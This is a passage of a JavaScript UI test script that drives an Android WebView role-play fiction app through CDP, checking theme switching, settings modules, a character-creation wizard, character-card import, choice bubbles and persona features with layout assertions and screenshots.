        const inkAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-workbench-back"]')?.click();
          await sleep(160);
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
          await waitFor(() => document.documentElement.dataset.theme === 'ink-night', 5000, 'ink-night');
          document.querySelector('[data-testid="tab-tavern"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="workshop-bento-hub"]'),
            8000,
            'ink workshop bento hub',
          );
          await sleep(220);
          return {
            noOverflow: document.documentElement.scrollWidth <= document.documentElement.clientWidth,
          };
        })()`);

        assert.equal(inkAudit.noOverflow, true, 'Ink-Night Bento Hub overflowed');
        captureAndroidScreen('29d-stage6d-ink-workbench-3d.png');

        // Restore Paper cleanly
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
          await sleep(160);
        })()`);

        return `bentoCards=5/5, ext+compassSync=OK, inkDarkroom=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 30: Stage 6E Streamlined 4-Module Settings Sanctuary, Compact 3-Realm Paper Strip & Reading Hourglass
    // -----------------------------------------------------------------------
    await runCase(
      '30. Stage 6E: Orb-Free Paper Realm Strip, Real Reading Hourglass, 4 Modules & Workshop Deep-Links',
      async () => {
        const mainAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(180);
          const backBtn = document.querySelector('[data-testid="settings-back"]');
          if (backBtn && backBtn.getClientRects().length) {
            backBtn.click();
            await sleep(180);
          }

          await waitFor(
            () => document.querySelector('[data-testid="settings-realm-strip"]'),
            8000,
            'stage 6E compact realm strip',
          );

          const heading = document.querySelector('[data-testid="settings-collapsible-header"] h1');
          const headingTop = heading ? Math.round(heading.getBoundingClientRect().top) : 0;
          const moduleCount = document.querySelectorAll(
            '[data-testid="settings-primary-list"] .pref-nav-card > button',
          ).length;
          const hourglassHeadline =
            document.querySelector('[data-testid="settings-hourglass-headline"]')?.textContent?.trim() || '';
          const hasShortcut = Boolean(document.querySelector('[data-testid="settings-workshop-shortcut"]'));
          const hasLegacyOrbs = Boolean(document.querySelector('[data-testid="tri-realm-sanctuary-card"]'));
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          await sleep(180);

          return {
            headingTop,
            moduleCount,
            hourglassHeadline,
            hasShortcut,
            hasLegacyOrbs,
            noOverflow,
          };
        })()`);

        assert.ok(mainAudit.headingTop >= 18, `Settings heading too close to top: ${mainAudit.headingTop}px`);
        assert.equal(mainAudit.moduleCount, 4, `Expected 4 primary global settings modules, got ${mainAudit.moduleCount}`);
        assert.ok(mainAudit.hourglassHeadline.length > 0, 'Reading hourglass headline missing');
        assert.equal(mainAudit.hasShortcut, true, 'Workshop shortcut card missing');
        assert.equal(mainAudit.hasLegacyOrbs, false, 'Legacy 3D orbs should be removed');
        assert.equal(mainAudit.noOverflow, true, 'Stage 6E settings main screen overflowed');
        captureAndroidScreen('30a-stage6e-paper-settings-main.png');

        // Tap Clear & Ink-Night paper swatch cards
        const clearTheme = await cdp.evalJs(`(async () => {
          document.querySelector('[data-testid="settings-quick-realm-clear"]')?.click();
          await new Promise((r) => setTimeout(r, 200));
          return document.documentElement.dataset.theme;
        })()`);
        assert.equal(clearTheme, 'clear', 'Compact realm strip did not switch to Clear');
        captureAndroidScreen('30b-stage6e-clear-settings-main.png');

        const inkTheme = await cdp.evalJs(`(async () => {
          document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
          await new Promise((r) => setTimeout(r, 200));
          return document.documentElement.dataset.theme;
        })()`);
        assert.equal(inkTheme, 'ink-night', 'Compact realm strip did not switch to Ink-Night');
        captureAndroidScreen('30c-stage6e-ink-settings-main.png');

        // Verify Vault & Archive module (Android KeyStore status)
        const subAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
          await waitFor(() => document.documentElement.dataset.theme === 'paper', 6000, 'paper restore');
          await sleep(160);

          document.querySelector('[data-testid="settings-vault-archive"]')?.click();
          const vaultCard = await waitFor(
            () => document.querySelector('[data-testid="vault-status-card"]'),
            6000,
            'vault-status-card',
          );
          const vaultText = vaultCard.textContent || '';
          const noOverflowVault = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          await sleep(220);
          return { vaultText, noOverflowVault };
        })()`);

        assert.match(subAudit.vaultText, /Android KeyStore/, `Expected Android KeyStore in Vault card, got: ${subAudit.vaultText}`);
        assert.equal(subAudit.noOverflowVault, true, 'Vault & Archive sub-page overflowed');
        captureAndroidScreen('30d-stage6e-paper-vault-archive.png');

        const deepLinkAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-vault-open-compass"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="workshop-compass-routes-host"]'),
            6000,
            'workshop-compass-routes-host from vault shortcut',
          );
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="settings-go-workshop-tuning"]'),
            6000,
            'settings-go-workshop-tuning',
          );
          document.querySelector('[data-testid="settings-go-workshop-tuning"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="workshop-tuning-params-host"]'),
            6000,
            'workshop-tuning-params-host from settings shortcut',
          );
          const rendererCount = window.__ubSanctuary3dMetrics?.rendererCreatedCount ?? 0;
          const activeCount = window.__ubSanctuary3dMetrics?.activeRendererCount ?? 0;
          return { rendererCount, activeCount };
        })()`);

        assert.equal(deepLinkAudit.rendererCount, 1, `WebGLRenderer leaked! Created=${deepLinkAudit.rendererCount}`);
        assert.equal(deepLinkAudit.activeCount, 1, `Expected 1 active shared renderer, got ${deepLinkAudit.activeCount}`);

        return `webgl=1(dpr=${mainAudit.metrics?.dpr}), swipe=paper->clear->ink, modules=4/4, hourglass="${mainAudit.hourglassHeadline}", keystore+workshopLinks=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 31: Stage 7A 4-Step Character Wizard, Chapter Entry Picker, Single-Roll Blind Box, Default-On Fate Dice & Feature Model Routing
    // -----------------------------------------------------------------------
    await runCase(
      '31. Stage 7A: 4-Step Character Wizard, Ch.1 Default Entry, Blind-Box 3D Flip, Default-On Fate Dice & Feature Routing',
      async () => {
        const step1Audit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-theater"]')?.click();
          await sleep(180);
          const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
          if (backLobby && backLobby.getClientRects().length) {
            backLobby.click();
            await sleep(200);
          }
          await waitFor(() => document.querySelector('[data-testid="theater-lobby"]'), 8000, 'theater-lobby');
          document.querySelector('[data-testid="btn-lobby-start-book"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="story-launch-wizard"]'), 8000, 'story-launch-wizard');
          await sleep(240);

          const dockHidden =
            document.querySelector('[data-testid="mobile-floating-dock"]')?.getAttribute('data-dock-hidden') === 'true';
          const modelStripText =
            document.querySelector('[data-testid="wizard-decon-model-strip"]')?.textContent?.trim() || '';
          const entryStartActive = Boolean(
            document.querySelector('[data-testid="wizard-entry-start"]')?.classList.contains('is-active'),
          );

          const nameInput = await waitFor(
            () => document.querySelector('[data-testid="wizard-input-rolename"]'),
            6000,
            'wizard-input-rolename',
          );
          const setter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value')?.set;
          if (setter) setter.call(nameInput, '沈惊蛰');
          else nameInput.value = '沈惊蛰';
          nameInput.dispatchEvent(new Event('input', { bubbles: true }));
          nameInput.dispatchEvent(new Event('change', { bubbles: true }));
          await sleep(120);

          document.querySelector('[data-testid="wizard-btn-save-template"]')?.click();
          const tplNotice = await waitFor(
            () => {
              const txt = document.querySelector('[data-testid="wizard-template-notice"]')?.textContent || '';
              return txt.includes('沈惊蛰') ? txt : null;
            },
            6000,
            'template saved notice',
          );

          const body = document.querySelector('.wiz-body');
          if (body) body.scrollTop = 0;
          await sleep(180);

          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          const card = document.querySelector('.wiz-card');
          const cardNoOverflow = !card || card.scrollWidth <= card.clientWidth + 2;

          return { dockHidden, modelStripText, entryStartActive, tplNotice, noOverflow, cardNoOverflow };
        })()`);

        assert.equal(step1Audit.dockHidden, true, 'Mobile Dock must stay hidden inside 4-step wizard');
        assert.ok(step1Audit.modelStripText.includes('Thinking:'), `Expected Thinking label in strip, got: ${step1Audit.modelStripText}`);
        assert.equal(step1Audit.entryStartActive, true, 'Chapter entry should default to Chapter 1');
        assert.equal(step1Audit.noOverflow, true, 'Stage 7A Step 1 overflowed horizontally');
        assert.equal(step1Audit.cardNoOverflow, true, 'Stage 7A Step 1 card inputs overflowed');
        captureAndroidScreen('31a-stage7a-paper-step1.png');

        const step4Audit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // Step 2: Compass
          document.querySelector('[data-testid="wizard-btn-next"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="wizard-pane-step2"]'), 6000, 'step2');
          const slider = document.querySelector('[data-testid="compass-slider-speechTone"]');
          if (slider) {
            const setter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value')?.set;
            if (setter) setter.call(slider, '78');
            else slider.value = '78';
            slider.dispatchEvent(new Event('input', { bubbles: true }));
            slider.dispatchEvent(new Event('change', { bubbles: true }));
          } else {
            document.querySelector('[data-testid="compass-speechTone-2"]')?.click();
          }
          await sleep(120);

          // Step 3: Origin & Companion
          document.querySelector('[data-testid="wizard-btn-next"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="wizard-pane-step3"]'), 6000, 'step3');
          document.querySelector('[data-testid="wizard-toggle-companion"]')?.click();
          const compInput = await waitFor(
            () => document.querySelector('[data-testid="wizard-companion-name"]'),
            4000,
            'wizard-companion-name',
          );
          const setter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value')?.set;
          if (setter) setter.call(compInput, '林素衣');
          else compInput.value = '林素衣';
          compInput.dispatchEvent(new Event('input', { bubbles: true }));
          compInput.dispatchEvent(new Event('change', { bubbles: true }));
          await sleep(100);

          // Step 4: Difficulty, Radar, Single-Roll Blind Box
          document.querySelector('[data-testid="wizard-btn-next"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="wizard-pane-step4"]'), 6000, 'step4');
          document.querySelector('[data-testid="wizard-difficulty-breeze"]')?.click();
          await sleep(150);

          const hasRadar = Boolean(document.querySelector('[data-testid="wizard-attribute-radar"]'));
          document.querySelector('[data-testid="wizard-tab-traits"]')?.click();
          await sleep(120);
          const rollBtn = await waitFor(
            () => document.querySelector('[data-testid="wizard-btn-roll-trait"]'),
            5000,
            'wizard-btn-roll-trait',
          );
          rollBtn.scrollIntoView({ block: 'center' });
          await sleep(120);
          rollBtn.click();

          const revealed = await waitFor(
            () => {
              const st = document.querySelector('[data-testid="blindbox-trait-stage"]');
              return st && st.getAttribute('data-flip-state') === 'revealed' ? st : null;
            },
            6000,
            'blindbox-trait-stage revealed',
          );
          revealed.scrollIntoView({ block: 'center' });
          await sleep(220);

          return { hasRadar, revealed: Boolean(revealed) };
        })()`);

        assert.equal(step4Audit.hasRadar, true, '6-axis attribute SVG radar missing');
        assert.equal(step4Audit.revealed, true, 'Single-roll trait blind box did not flip to revealed');
        captureAndroidScreen('31b-stage7a-paper-step4-blindbox.png');

        const launchAndRouting = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-accept-rolled-trait"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="wizard-equipped-traits"]'), 5000, 'equipped traits');
          document.querySelector('[data-testid="wizard-btn-launch"]')?.click();
          await waitFor(
            () => !document.querySelector('[data-testid="story-launch-wizard"]'),
            10000,
            'wizard closed after launch',
          );
          const stageText = (await waitFor(
            () => {
              const el = document.querySelector('[data-testid="theater-stage"]');
              return el && el.textContent && el.textContent.includes('沈惊蛰') ? el.textContent : null;
            },
            10000,
            'launched opening prose with protagonist name',
          )) || '';
          const fateDiceDefaultOn = Boolean(document.querySelector('[data-testid="btn-open-fate-dice"]'));

          // Check Feature Model Routing & Station Reuse in Workshop Compass
          document.querySelector('[data-testid="btn-theater-back-lobby"]')?.click();
          await sleep(160);
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="settings-go-workshop-compass"]'),
            6000,
            'settings-go-workshop-compass',
          );
          document.querySelector('[data-testid="settings-go-workshop-compass"]')?.click();
          const routingCard = await waitFor(
            () => document.querySelector('[data-testid="feature-model-routing-card"]'),
            8000,
            'feature-model-routing-card',
          );
          const hasCloneBtn = Boolean(document.querySelector('[data-testid="route-clone-site"]'));
          routingCard.scrollIntoView({ block: 'start' });
          await sleep(220);

          return {
            hasProtagonistOpening: stageText.includes('沈惊蛰'),
            fateDiceDefaultOn,
            hasRoutingCard: Boolean(routingCard),
            hasCloneBtn,
          };
        })()`);

        assert.equal(launchAndRouting.hasProtagonistOpening, true, 'Launched story missing protagonist opening');
        assert.equal(launchAndRouting.fateDiceDefaultOn, true, '3D Fate Dice must be default ON for Stage 7A wizard session');
        assert.equal(launchAndRouting.hasRoutingCard, true, 'Feature model routing card missing in ModelRoutes');
        assert.equal(launchAndRouting.hasCloneBtn, true, 'Same-site clone button missing on route card');
        captureAndroidScreen('31c-stage7a-paper-model-routing.png');

        return `ch1Default=OK, templateSQLite=OK, blindBox3D=OK, fateDiceDefaultOn=OK, featureRouting+clone=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 32: Stage 7B Protagonist 3D Card Book, AI Cast Review & Dynamic Bonds, Multi-Greeting, Persona, Action Templates & <options> Bubbles
    // -----------------------------------------------------------------------
    await runCase(
      '32. Stage 7B: Multi-Greeting, <options> Bubbles, Templates, Persona, AI Cast Review & Protagonist 3D Card Book',
      async () => {
        const chatsBefore7B = telemetry.chatHits;
        const castReviewsBefore7B = telemetry.castReviewHits;
        const multiCardJson = JSON.stringify({
          spec: 'chara_card_v2',
          spec_version: '2.0',
          data: {
            name: '雾港调查员',
            description: '旧港档案室值守者。',
            personality: '冷静克制。',
            scenario: '雾夜三楼走廊',
            first_mes: '雨势渐密，林素衣替{{user}}推开木门：“先别开主灯。”',
            alternate_greetings: [
              '走廊尽头的感应灯暗了下去。林素衣把怀表按在掌心，回头看向{{user}}。',
              '雾气漫过门槛，桌上只剩半截尚温的红蜡烛与一份未拆封的旧卷宗。\n\n<options>\n请选择下一步行动：\n1. 请 <char> 先点亮红蜡烛照向门缝\n2. 由 <user> 拆开桌上的旧卷宗核对日期\n3. 保持静默，侧耳听走廊里的脚步方向\n</options>',
            ],
          },
        });

        const stageAndControls = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // 1. Import multi-greeting character card via Workshop list view
          document.querySelector('[data-testid="tab-tavern"]')?.click();
          await sleep(220);
          const listBtn = await waitFor(
            () => document.querySelector('[data-testid="workshop-view-list"]'),
            8000,
            'workshop-view-list',
          );
          if (listBtn.getAttribute('aria-pressed') !== 'true') {
            listBtn.click();
            await sleep(200);
          }
          const cardInput = await waitFor(
            () => document.querySelector('[data-testid="input-import-card"]'),
            8000,
            'input-import-card',
          );
          const dt = new DataTransfer();
          dt.items.add(
            new File([${JSON.stringify(multiCardJson)}], 'stage7b-multi-greeting.json', {
              type: 'application/json',
            }),
          );
          cardInput.files = dt.files;
          cardInput.dispatchEvent(new Event('change', { bubbles: true }));
          await waitFor(
            () => document.body.innerText.includes('雾港调查员'),
            10000,
            'imported multi-greeting card',
          );

          // 2. Open Theater Lobby -> Card Picker -> Preview alternate greetings -> Launch greeting #2
          document.querySelector('[data-testid="tab-theater"]')?.click();
          await sleep(200);
          const backLobby = document.querySelector('[data-testid="btn-theater-back-lobby"]');
          if (backLobby && backLobby.getClientRects().length) {
            backLobby.click();
            await sleep(200);
          }
          await waitFor(() => document.querySelector('[data-testid="btn-lobby-start-card"]'), 8000, 'btn-lobby-start-card');
          document.querySelector('[data-testid="btn-lobby-start-card"]')?.click();
          const cardItem = await waitFor(
            () =>
              Array.from(document.querySelectorAll('[data-testid="picker-card-item"]')).find((el) =>
                el.textContent?.includes('雾港调查员'),
              ),
            8000,
            'picker-card-item 雾港调查员',
          );
          cardItem.click();
          await waitFor(() => document.querySelector('[data-testid="greeting-preview-card"]'), 6000, 'greeting-preview-card');
          document.querySelector('[data-testid="btn-greeting-preview-next"]')?.click();
          await sleep(140);
          document.querySelector('[data-testid="btn-start-card-with-greeting"]')?.click();

          // 3. Switch in-stage to greeting #3 and verify <options> bubbles extracted cleanly
          await waitFor(() => document.querySelector('[data-testid="stage-greeting-switcher"]'), 8000, 'stage-greeting-switcher');
          document.querySelector('[data-testid="btn-stage-greeting-next"]')?.click();
          await waitFor(
            () => document.querySelectorAll('[data-testid="turn-choice-bubble"]').length === 3,
            8000,
            '3 extracted choice bubbles',
          );
          const rawTagLeaked = (document.querySelector('[data-testid="theater-turn"]')?.textContent || '').includes('<options>');

          // 4. Local-only choice bubble selection + non-overwriting append banner
          const bubbles = document.querySelectorAll('[data-testid="turn-choice-bubble"]');
          bubbles[0].click();
          await sleep(120);
          bubbles[2].click();
          await waitFor(() => document.querySelector('[data-testid="draft-append-banner"]'), 5000, 'draft-append-banner');
          document.querySelector('[data-testid="btn-confirm-append-draft"]')?.click();
          await sleep(120);
          const draftAfterAppend = document.querySelector('[data-testid="input-theater-action"]')?.value || '';

          // 5. Action Templates Sheet: save current draft as SQLite favorite + replace draft
          document.querySelector('[data-testid="btn-toggle-suggestions"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="btn-open-action-templates"]'), 5000, 'btn-open-action-templates');
          document.querySelector('[data-testid="btn-open-action-templates"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="action-templates-sheet"]'), 6000, 'action-templates-sheet');
          document.querySelector('[data-testid="btn-save-draft-as-template"]')?.click();
          const setVal = (el, val) => {
            const proto = el.tagName === 'TEXTAREA' ? window.HTMLTextAreaElement.prototype : window.HTMLInputElement.prototype;
            const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };
          const titleInput = await waitFor(() => document.querySelector('[data-testid="input-template-title"]'), 4000, 'input-template-title');
          setVal(titleInput, '雾夜原生收藏');
          await sleep(80);
          document.querySelector('[data-testid="btn-confirm-save-template"]')?.click();
          await waitFor(() => document.querySelectorAll('[data-testid="template-favorite-item"]').length >= 1, 6000, 'saved favorite template');
          document.querySelector('[data-testid="btn-tpl-mode-replace"]')?.click();
          await sleep(80);
          document.querySelector('[data-testid="btn-apply-template-tpl-observe"]')?.click();
          await waitFor(() => !document.querySelector('[data-testid="action-templates-sheet"]'), 6000, 'templates sheet closed');
          const draftAfterReplace = document.querySelector('[data-testid="input-theater-action"]')?.value || '';

          // 6. Persona Quick Picker via Theater Drawer -> personalize <user>
          document.querySelector('[data-testid="btn-open-theater-drawer"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="drawer-tab-persona"]'), 5000, 'drawer-tab-persona');
          document.querySelector('[data-testid="drawer-tab-persona"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="persona-picker-sheet"]'), 6000, 'persona-picker-sheet');
          document.querySelector('[data-testid="btn-persona-new"]')?.click();
          const pName = await waitFor(() => document.querySelector('[data-testid="input-persona-name"]'), 4000, 'input-persona-name');
          setVal(pName, '沈砚');
          await sleep(80);
          document.querySelector('[data-testid="btn-save-persona"]')?.click();
          const applyBtn = await waitFor(() => document.querySelector('[data-testid="btn-apply-persona"]'), 6000, 'btn-apply-persona');
          applyBtn.click();
          await waitFor(
            () => document.querySelector('[data-testid="persona-current-name"]')?.textContent?.trim() === '沈砚',
            6000,
            'persona bound to 沈砚',
          );
          document.querySelector('[data-testid="btn-close-sheet"]')?.click();
          await waitFor(() => !document.querySelector('[data-testid="persona-picker-sheet"]'), 6000, 'persona sheet closed');
          const personalizedBubble = document.querySelectorAll('[data-testid="turn-choice-bubble"]')[1]?.textContent || '';

          return {
            rawTagLeaked,
            draftAfterAppend,
            draftAfterReplace,
            personalizedBubble,
          };
        })()`);

        assert.equal(stageAndControls.rawTagLeaked, false, 'Raw <options> tag leaked into rendered prose');
        assert.ok(stageAndControls.draftAfterAppend.includes('\n'), `Append did not join lines: ${stageAndControls.draftAfterAppend}`);
        assert.ok(stageAndControls.draftAfterReplace.includes('观察对方的神情'), `Template replace failed: ${stageAndControls.draftAfterReplace}`);
        assert.ok(stageAndControls.personalizedBubble.includes('沈砚'), `Persona personalization failed: ${stageAndControls.personalizedBubble}`);
        assert.equal(telemetry.chatHits, chatsBefore7B, 'Local options/templates/persona must trigger 0 chat requests');
        captureAndroidScreen('32a-stage7b-stage-greetings-options.png');

        // 7. Protagonist 3D Card Book + Real Native Java SSE AI Cast Review & Dynamic Bond + Upgraded 3D Deck
        const cardBookAndDeck = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="theater-floating-orb"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="orb-action-cardbook"]'), 5000, 'orb-action-cardbook');
          document.querySelector('[data-testid="orb-action-cardbook"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="protagonist-card-book"]'), 6000, 'protagonist-card-book');

          // Trigger real AI Cast Review over Java UnboundBridge LAN HTTP SSE
          const aiBtn = await waitFor(() => document.querySelector('[data-testid="btn-cardbook-ai-review"]'), 6000, 'btn-cardbook-ai-review');
          aiBtn.click();
          const badge = await waitFor(
            () => {
              const item = document.querySelector('[data-testid="cardbook-bond-item"][data-cast-name="林素衣"]');
              return item?.querySelector('[data-testid="cardbook-favor-badge"]') || null;
            },
            15000,
            'AI archived 林素衣 with dynamic bond badge',
          );
          const favorText = badge.textContent?.trim() || '';
          const filteredJunk = !document.querySelector('[data-testid="cardbook-bond-item"][data-cast-name="前门"]');

          // Flip Protagonist 3D Card to back & verify 6-axis radar
          const sheetBody = document.querySelector('.st-sheet-body');
          if (sheetBody) sheetBody.scrollTop = 0;
          await sleep(120);
          document.querySelector('[data-testid="btn-flip-protagonist-card"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="protagonist-3d-card"]')?.getAttribute('data-flipped') === 'true',
            5000,
            'protagonist card flipped',
          );
          const hasRadar = Boolean(document.querySelector('[data-testid="wizard-attribute-radar"]'));
          await sleep(620);
          const cardRect = document.querySelector('[data-testid="protagonist-3d-card"]')?.getBoundingClientRect();
          const cardHeight = Math.round(cardRect?.height || 0);
          return { favorText, filteredJunk, hasRadar, cardHeight };
        })()`);

        assert.equal(cardBookAndDeck.favorText, '信任', `Expected AI Cast Review bond 信任, got ${cardBookAndDeck.favorText}`);
        assert.equal(cardBookAndDeck.filteredJunk, true, 'AI Cast Review did not filter out invalid location name 前门');
        assert.equal(cardBookAndDeck.hasRadar, true, 'Protagonist 3D Card back missing 6-axis SVG radar');
        assert.ok(cardBookAndDeck.cardHeight >= 400, `Protagonist 3D card collapsed on WebView 91: height=${cardBookAndDeck.cardHeight}px`);
        assert.ok(telemetry.castReviewHits >= castReviewsBefore7B + 1, 'Expected real native Java SSE AI Cast Review request');
        captureAndroidScreen('32b-stage7b-cardbook-back-bonds.png');

        const deckCheck = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // Save protagonist profile so Slot 0 in 3D Deck shows Protagonist Card
          document.querySelector('[data-testid="btn-cardbook-edit"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="btn-cardbook-attr-inc-wit"]'), 5000, 'btn-cardbook-attr-inc-wit');
          document.querySelector('[data-testid="btn-cardbook-attr-inc-wit"]')?.click();
          document.querySelector('[data-testid="btn-cardbook-save-profile"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="cardbook-feedback"]')?.textContent?.includes('主角档案已写入本局'),
            6000,
            'protagonist profile saved',
          );

          if (!document.querySelector('[data-testid="btn-cardbook-open-deck"]')?.getClientRects().length) {
            document.querySelector('[data-testid="btn-cardbook-more-actions"]')?.click();
            await waitFor(
              () => document.querySelector('[data-testid="btn-cardbook-open-deck"]')?.getClientRects().length,
              5000,
              'btn-cardbook-open-deck visible',
            );
          }
          document.querySelector('[data-testid="btn-cardbook-open-deck"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="character-deck-overlay"]'), 6000, 'character-deck-overlay');
          const slot0Kind = document.querySelector('[data-testid="deck-fan-card"][data-offset="0"]')?.getAttribute('data-card-kind');
          document.querySelector('[data-testid="btn-deck-next"]')?.click();
          await sleep(220);
          const favorPill = document.querySelector('[data-testid="deck-favor-pill"]')?.textContent?.trim() || '';
          return { slot0Kind, favorPill };
        })()`);

        assert.equal(deckCheck.slot0Kind, 'protagonist', `Expected Slot 0 protagonist card, got ${deckCheck.slot0Kind}`);
        assert.equal(deckCheck.favorPill, '信任', `Expected deck favor pill 信任, got ${deckCheck.favorPill}`);
        captureAndroidScreen('32c-stage7b-deck-bond.png');

        await cdp.evalJs(`document.querySelector('[data-testid="btn-close-deck"]')?.click(); true`);

        return `greetings=3, optionsBubbles=3, templates+persona=OK, aiCastReview(filtered前门+林素衣信任)=OK, deckProtag+Bond=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 33: Stage 7C Anti-Face-Swap Anchors, Multi-Style Presets, [img:] Shoot & Directed Retake, Group Rounds & Java Base64 TTS
    // -----------------------------------------------------------------------
    await runCase(
      '33. Stage 7C: Anti-Face-Swap Anchors, Multi-Style Presets, [img:] Shoot & Directed Retake, Group Rounds & Java Base64 TTS',
      async () => {
        const ttsBefore7C = telemetry.ttsHits;
        const imagesBefore7C = telemetry.imageHits;
        const chatsBefore7C = telemetry.chatHits;

        // 1. Configure Custom OpenAI-compatible TTS route (LAN HTTP + AndroidKeyStore key) + bind 林晚 -> shimmer + Audition via Java Base64 stream
        const ttsSetup = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          const setVal = (el, val) => {
            const proto =
              el.tagName === 'TEXTAREA'
                ? window.HTMLTextAreaElement.prototype
                : el.tagName === 'SELECT'
                  ? window.HTMLSelectElement.prototype
                  : window.HTMLInputElement.prototype;
            const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
            if (setter) setter.call(el, val);
            else el.value = val;
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
          };

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(220);
          const backBtn = document.querySelector('[data-testid="settings-back"]');
          if (backBtn && backBtn.getClientRects().length) {
            backBtn.click();
            await sleep(180);
          }
          const compassBtn = await waitFor(
